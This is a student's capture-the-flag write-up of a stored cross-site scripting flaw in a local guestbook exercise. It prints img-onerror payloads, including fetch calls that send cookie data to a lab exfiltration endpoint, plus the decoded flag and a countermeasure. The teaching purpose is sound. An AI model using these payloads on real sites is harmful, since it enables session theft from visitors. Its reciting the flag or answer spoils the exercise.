Write-up Guestbook
=============================

Organisational 
--------------


**Name**: `Luca Artinian`  
**Student ID**: `2052772`  
**Exercise**: `06_guestbook`

Do we have permission to share and discuss (an anonymized version of) your write-up? (Yes/No)  
**Permission granted**: `Yes`


Write-up
--------

### 1. Flag

**Flag**: `SPRITZ{stored_xss_steals_cookies}`


### 2. Vulnerability

**Name**: `Stored Cross-Site Scripting`

**Description**: The **Guestbook** allows users to post messages that are persisted on the server and subsequently rendered as HTML on the webpage. Due to insufficient sanitization or escaping, attackers can inject executable *JavaScript* through these messages, which can execute in the browser of anyone viewing the guestbook, including the administrator.

**How did you identify it?**: Navigating to the address `http://127.0.0.1:8106/` shows a **Guestbook** and prompts me to post a message. Posting `Hello, World!` displayed the text as-is on the webpage, while posting the message `<script>Hello, World!</script>` simply displayed the text *Hello, World!* without the HTML tags. This showed how the HTML tags were somehow being removed or treated differently. 

I then posted the message `<img src="x" onerror="alert(1)">`, as shown in the slides. The invalid image source `x` caused an image-loading error, triggering the `onerror` event handler, which executed the *JavaScript* function `alert(1)` and displayed a popup.

Refreshing the page triggered the popup again, confirming that the malicious comment was stored and that its *JavaScript* executed whenever the guestbook was loaded.


### 3. Weakness

**Description**: The **Guestbook** does not adequately sanitize or escape user-submitted messages before rendering them as *HTML*. Although some *HTML* tags appear to be filtered, executable event handlers such as `onerror` are still allowed. Consequently, malicious *JavaScript* can be stored and executed when users visit the webpage.

### 4. Exploit

**Name**: Stored XSS with Exposed Session Value

**Description**: After confirming message persistence and *JavaScript* execution, I investigated whether the onerror handler could initiate HTTP requests to the provided `/exfil` endpoint using JavaScript's `fetch()` function. Visiting `/exfil` returned the text `ok`. Subsequently, the `/c2` admin panel displayed a table containing the recorded *GET* request to `/exfil`, with the source `visitor`.

Since `alert(1)` executed successfully, I replaced it with the `fetch()` function in two subsequent tests. Posting the comments `<img src="x" onerror="fetch('/exfil?data=js-test')">` and `<img src="x" onerror="fetch('/exfil?data=guestbook-proof')">` displayed them in the list as *broken-image* icons. The `/c2` admin panel recorded both *GET* requests with the source `visitor` and the data values `data=js-test` and `data=guestbook-proof`, respectively.

**How does it work? (Cause/Effect)**: Posting the message `<img src="x" onerror="fetch('/exfil?document.cookie')">` causes the application to store the comment, which is subsequently rendered as HTML in the guestbook. 

The `<img>` fails to load as the `"x"` URL provided is invalid, triggering the `onerror` event, which then sends an HTTP request through `"fetch('/exfil?document.cookie')"`. Unlike the previous tests, this payload resulted in an `admin-bot` entry containing a session value. The difference appears related to the presence of `document.cookie`, although it is included as literal text in the URL rather than evaluated as a *JavaScript* property.

After posting the message, navigating to the admin panel displayed a *GET* request performed by `admin-bot (simulated browser)`, containing a *Base64* session value in its **data** column: `session=U1BSSVRae3N0b3JlZF94c3Nfc3RlYWxzX2Nvb2tpZXN9`.

Decoding this value directly in the shell using the command below revealed the flag.

```bash
echo U1BSSVRae3N0b3JlZF94c3Nfc3RlYWxzX2Nvb2tpZXN9 | base64 -d
```

### 5. Countermeasures

**Name and briefly describe one Countermeasure**: `HTML Output Escaping`: the application should escape user-controlled messages when rendering them, so that HTML tags are displayed as ordinary text rather than interpreted as executable HTML.

**How would it affect your exploit?**: The injected `<img>` tag would be displayed as literal text rather than interpreted as an HTML element. Consequently, the browser would not attempt to load the image, and the `onerror` handler would never execute.

### 6. Comments

-/-
